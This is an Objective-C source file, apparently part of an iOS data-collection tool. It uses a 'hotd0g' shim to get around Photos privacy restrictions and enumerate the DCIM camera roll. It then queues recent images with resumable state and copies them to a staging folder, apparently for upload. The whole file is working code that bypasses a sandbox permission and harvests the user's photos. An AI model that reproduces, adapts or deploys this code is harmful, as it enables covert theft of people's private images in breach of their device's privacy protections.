#import "WQLPhotosHotdog.h"
#import <dispatch/dispatch.h>
#import "Hotd0gShim.h"
#import "WQLLog.h"
#import "WQLHotdogToken.h"
#import "WQLHotdog.h"
#import <dirent.h>
#import <fcntl.h>
#import <string.h>
#import <sys/stat.h>

static NSString *const kDCIM = @"/private/var/mobile/Media/DCIM";
static NSString *const kSeenName = @"_seen.json";
static NSString *const kPendingName = @"_pending.json";

static NSSet<NSString *> *wqp_image_exts(void)
{
    static NSSet *s;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        s = [NSSet setWithArray:@[@"heic", @"heif", @"jpg", @"jpeg", @"png", @"gif"]];
    });
    return s;
}

static NSSet<NSString *> *wqp_video_exts(void)
{
    static NSSet *s;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        s = [NSSet setWithArray:@[@"mov", @"mp4", @"m4v", @"avi", @"3gp"]];
    });
    return s;
}

#pragma mark - JSON

static NSDictionary *wqp_read_json(NSString *path)
{
    NSData *d = [NSData dataWithContentsOfFile:path];
    if (!d.length) return @{};
    id o = [NSJSONSerialization JSONObjectWithData:d options:0 error:NULL];
    return [o isKindOfClass:NSDictionary.class] ? o : @{};
}

static NSArray *wqp_read_array(NSString *path)
{
    NSData *d = [NSData dataWithContentsOfFile:path];
    if (!d.length) return @[];
    id o = [NSJSONSerialization JSONObjectWithData:d options:0 error:NULL];
    return [o isKindOfClass:NSArray.class] ? o : @[];
}

static BOOL wqp_write_json(NSString *path, id obj)
{
    NSData *d = [NSJSONSerialization dataWithJSONObject:obj options:0 error:NULL];
    if (!d.length) return NO;
    NSString *tmp = [path stringByAppendingString:@".tmp"];
    if (![d writeToFile:tmp atomically:YES]) return NO;
    [[NSFileManager defaultManager] removeItemAtPath:path error:NULL];
    return [[NSFileManager defaultManager] moveItemAtPath:tmp toPath:path error:NULL];
}

static NSString *wqp_seen_path(NSString *root)    { return [root stringByAppendingPathComponent:kSeenName]; }
static NSString *wqp_pending_path(NSString *root) { return [root stringByAppendingPathComponent:kPendingName]; }

#pragma mark - DCIM 访问

typedef void (^WQPDirBlock)(NSString *rel, NSString *full);

/// 用 hotd0g 官方 shim 直接对路径做 Photos 越权（实测可用的那条路）。
/// 成功后 scope 由 shim 内部持有（不释放），本进程后续可直接 opendir/open。
static BOOL wqp_shim_grant(NSString *path)
{
    if (!path.length) return NO;

    // 同一路径 60 秒内只尝试一次，避免每个文件都走一遍 connect/traversal
    static NSMutableDictionary<NSString *, NSNumber *> *cache;
    static dispatch_once_t once;
    static NSRecursiveLock *lock;
    dispatch_once(&once, ^{
        cache = [NSMutableDictionary new];
        lock = [NSRecursiveLock new];
        hd_set_logger(^(NSString *line) { WQLLogLine(@"[hotd0g] %@", line); });
    });
    NSString *cached = kDCIM;   // 一次 DCIM 授权覆盖其下所有文件
    [lock lock];
    NSNumber *v = cache[cached];
    [lock unlock];
    if (v && CFAbsoluteTimeGetCurrent() - v.doubleValue < 60) {
        // 上次成功过：目录权限已持有，直接看能不能打开
        struct stat st;
        if (stat(path.fileSystemRepresentation, &st) != 0) return NO;
        if (S_ISDIR(st.st_mode)) {
            DIR *d = opendir(path.fileSystemRepresentation);
            if (!d) return NO;
            closedir(d);
            return YES;
        }
        int fd = open(path.fileSystemRepresentation, O_RDONLY | O_NONBLOCK);
        if (fd < 0) return NO;
        close(fd);
        return YES;
    }

    NSDictionary *r = hd_photos_grant(path);
    WQLLogLine(@"[hotd0g] photos_grant %@ → ok=%@ err=%@",
               path.lastPathComponent, r[@"ok"] ?: @NO, r[@"error"] ?: @"-");
    if (![r[@"ok"] boolValue]) return NO;

    struct stat st;
    if (stat(path.fileSystemRepresentation, &st) != 0) return NO;
    if (S_ISDIR(st.st_mode)) {
        DIR *d = opendir(path.fileSystemRepresentation);
        if (!d) return NO;
        closedir(d);
    } else {
        int fd = open(path.fileSystemRepresentation, O_RDONLY | O_NONBLOCK);
        if (fd < 0) return NO;
        close(fd);
    }
    [lock lock];
    cache[cached] = @(CFAbsoluteTimeGetCurrent());
    [lock unlock];
    return YES;
}

/// 授权 DCIM 后在 token 生命周期内枚举：一级子目录 → 文件
static BOOL wqp_walk_dcim(void (^fileBlock)(NSString *rel, NSString *full, NSString *ext),
                          NSUInteger *outDirs,
                          NSUInteger *outPhotos,
                          NSUInteger *outVideos)
{
    NSString *detail = nil;
    // 优先走 hotd0g 官方 shim（实测可用，不依赖用户选 carrier）
    BOOL viaShim = wqp_shim_grant(kDCIM);
    int64_t token = -1;
    if (!viaShim) {
        token = [WQLHotdogToken tokenForPath:kDCIM detail:&detail];
        if (token <= 0) return NO;
    }

    NSFileManager *fm = [NSFileManager defaultManager];
    NSArray *subs = [fm contentsOfDirectoryAtPath:kDCIM error:NULL];
    if (!subs) { [WQLHotdogToken releaseHandle:token]; return NO; }

    NSUInteger dirs = 0, photos = 0, videos = 0;
    for (NSString *sub in [subs sortedArrayUsingSelector:@selector(compare:)]) {
        if ([sub hasPrefix:@"."]) continue;
        NSString *sdir = [kDCIM stringByAppendingPathComponent:sub];
        BOOL isDir = NO;
        if (![fm fileExistsAtPath:sdir isDirectory:&isDir] || !isDir) continue;
        dirs++;

        NSArray *files = [fm contentsOfDirectoryAtPath:sdir error:NULL];
        for (NSString *name in files) {
            if ([name hasPrefix:@"."]) continue;
            NSString *ext = name.pathExtension.lowercaseString;
            if (!ext.length) continue;
            NSString *full = [sdir stringByAppendingPathComponent:name];
            NSString *rel = [sub stringByAppendingPathComponent:name];

            BOOL isImg = [wqp_image_exts() containsObject:ext];
            BOOL isVid = [wqp_video_exts() containsObject:ext];
            if (isImg) photos++;
            else if (isVid) videos++;
            else continue;                      // .AAE / .TRIM 等一律跳过

            if (fileBlock) fileBlock(rel, full, ext);
        }
    }

    [WQLHotdogToken releaseHandle:token];
    if (outDirs) *outDirs = dirs;
    if (outPhotos) *outPhotos = photos;
    if (outVideos) *outVideos = videos;
    return YES;
}

#pragma mark - 实现

@implementation WQLPhotosHotdog

+ (BOOL)available
{
    if (![WQLHotdog enabled] || [WQLHotdog mode] == 0) return NO;
    if (wqp_shim_grant(kDCIM)) return YES;
    return [WQLHotdog canSign];
}

+ (WQLDCIMCount)survey
{
    WQLDCIMCount c = {0, 0, 0};
    wqp_walk_dcim(nil, &c.dirs, &c.photos, &c.videos);
    return c;
}

+ (NSArray<NSDictionary<NSString *, id> *> *)planInRoot:(NSString *)photosRoot
                                                 since:(NSTimeInterval)since
                                             maxPhotos:(NSUInteger)maxPhotos
                                                 limit:(uint64_t)maxBytes
                                               skipped:(NSUInteger *)skippedOut
{
    if (!photosRoot.length) return @[];
    [[NSFileManager defaultManager] createDirectoryAtPath:photosRoot
                             withIntermediateDirectories:YES attributes:nil error:NULL];

    NSDictionary *seen = wqp_read_json(wqp_seen_path(photosRoot));
    NSArray<NSDictionary *> *pending = wqp_read_array(wqp_pending_path(photosRoot));

    NSMutableArray<NSDictionary *> *out = [NSMutableArray array];
    NSMutableSet<NSString *> *picked = [NSMutableSet set];
    uint64_t bytes = 0;
    __block NSUInteger skipped = 0;

    // 1) pending 优先（断点续传）
    for (NSDictionary *it in pending) {
        if (![it isKindOfClass:NSDictionary.class]) continue;
        NSString *rel = it[@"rel"];
        if (!rel.length || [picked containsObject:rel]) continue;
        if (out.count >= maxPhotos) break;
        uint64_t sz = [it[@"size"] unsignedLongLongValue];
        if (bytes + sz > maxBytes) break;
        [out addObject:it];
        [picked addObject:rel];
        bytes += sz;
    }

    // 2) 扫新增（去重：rel + mtime + size）
    __block NSMutableArray<NSDictionary *> *found = [NSMutableArray array];
    wqp_walk_dcim(^(NSString *rel, NSString *full, NSString *ext) {
        if (![wqp_image_exts() containsObject:ext]) return;      // 只图片
        if ([picked containsObject:rel]) return;

        // lstat 在 sandbox 里可能被拒；退回 NSFileManager 属性
        unsigned long long sz = 0;
        double mt = 0;
        struct stat st;
        if (lstat(full.fileSystemRepresentation, &st) == 0) {
            sz = (unsigned long long)st.st_size;
            mt = (double)st.st_mtimespec.tv_sec;
        } else {
            NSDictionary *attrs = [[NSFileManager defaultManager] attributesOfItemAtPath:full error:NULL];
            if (!attrs) return;
            sz = [attrs[NSFileSize] unsignedLongLongValue];
            NSDate *md = attrs[NSFileModificationDate];
            mt = md ? md.timeIntervalSince1970 : 0;
        }

        NSDictionary *prev = seen[rel];
        if ([prev isKindOfClass:NSDictionary.class]) {
            if ([prev[@"mtime"] doubleValue] == mt &&
                [prev[@"size"] unsignedLongLongValue] == sz) {
                skipped++;
                return;                                          // 传过的不重复传
            }
        }
        (void)since;
        [found addObject:@{@"rel": rel, @"abs": full,
                           @"mtime": @(mt), @"size": @(sz)}];
    }, NULL, NULL, NULL);

    // 新的在前（mtime 倒序）
    [found sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        return [b[@"mtime"] compare:a[@"mtime"]];
    }];

    for (NSDictionary *it in found) {
        if (out.count >= maxPhotos) break;
        uint64_t sz = [it[@"size"] unsignedLongLongValue];
        if (bytes + sz > maxBytes) break;
        [out addObject:it];
        [picked addObject:it[@"rel"]];
        bytes += sz;
    }

    // 3) 立即写 pending（进程被杀也能续传）
    if (out.count) wqp_write_json(wqp_pending_path(photosRoot), out);
    if (skippedOut) *skippedOut = skipped;
    return out;
}

+ (NSString *)stageItem:(NSDictionary *)item toRoot:(NSString *)stageRoot
{
    NSString *rel = item[@"rel"];
    NSString *abs = item[@"abs"];
    if (!rel.length || !abs.length || !stageRoot.length) return nil;

    NSString *dir = [stageRoot stringByAppendingPathComponent:@"Photos"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir
                             withIntermediateDirectories:YES attributes:nil error:NULL];

    NSString *sub = rel.stringByDeletingLastPathComponent;
    NSString *name = rel.lastPathComponent;
    NSString *flat = sub.length ? [NSString stringWithFormat:@"%@_%@", sub, name] : name;
    NSString *dst = [dir stringByAppendingPathComponent:flat];

    [[NSFileManager defaultManager] removeItemAtPath:dst error:NULL];

    // 复制需要权限：优先用 shim 再授权一次；失败才退回自带 token
    BOOL viaShim = wqp_shim_grant(abs);
    int64_t token = -1;
    if (!viaShim) {
        token = [WQLHotdogToken tokenForPath:abs detail:NULL];
        if (token <= 0) return nil;
    }

    NSError *e = nil;
    BOOL ok = [[NSFileManager defaultManager] copyItemAtPath:abs toPath:dst error:&e];
    [WQLHotdogToken releaseHandle:token];
    if (!ok) return nil;
    return dst;
}

+ (void)markSeen:(NSDictionary *)item root:(NSString *)photosRoot
{
    NSString *rel = item[@"rel"];
    if (!rel.length) return;
    NSMutableDictionary *seen = [wqp_read_json(wqp_seen_path(photosRoot)) mutableCopy] ?: [NSMutableDictionary dictionary];
    seen[rel] = @{@"mtime": item[@"mtime"] ?: @0,
                  @"size": item[@"size"] ?: @0,
                  @"ts": @([[NSDate date] timeIntervalSince1970])};
    wqp_write_json(wqp_seen_path(photosRoot), seen);

    NSArray *pending = wqp_read_array(wqp_pending_path(photosRoot));
    NSMutableArray *rest = [NSMutableArray array];
    for (NSDictionary *p in pending) {
        if ([p isKindOfClass:NSDictionary.class] && ![p[@"rel"] isEqualToString:rel]) [rest addObject:p];
    }
    wqp_write_json(wqp_pending_path(photosRoot), rest);
}

+ (void)keepPending:(NSDictionary *)item root:(NSString *)photosRoot
{
    NSString *rel = item[@"rel"];
    if (!rel.length) return;
    NSArray *pending = wqp_read_array(wqp_pending_path(photosRoot));
    NSMutableArray *out = [NSMutableArray array];
    BOOL exists = NO;
    for (NSDictionary *p in pending) {
        if (![p isKindOfClass:NSDictionary.class]) continue;
        if ([p[@"rel"] isEqualToString:rel]) exists = YES;
        [out addObject:p];
    }
    if (!exists) [out addObject:item];
    wqp_write_json(wqp_pending_path(photosRoot), out);
}

+ (void)resetStateInRoot:(NSString *)photosRoot
{
    [[NSFileManager defaultManager] removeItemAtPath:wqp_seen_path(photosRoot) error:NULL];
    [[NSFileManager defaultManager] removeItemAtPath:wqp_pending_path(photosRoot) error:NULL];
}

+ (NSString *)statusLine
{
    WQLDCIMCount c = [self survey];
    return [NSString stringWithFormat:@"相册：%@ | DCIM 图片 %lu / 视频 %lu（不采）",
            [self available] ? @"hotd0g 可用" : @"hotd0g 不可用",
            (unsigned long)c.photos, (unsigned long)c.videos];
}

@end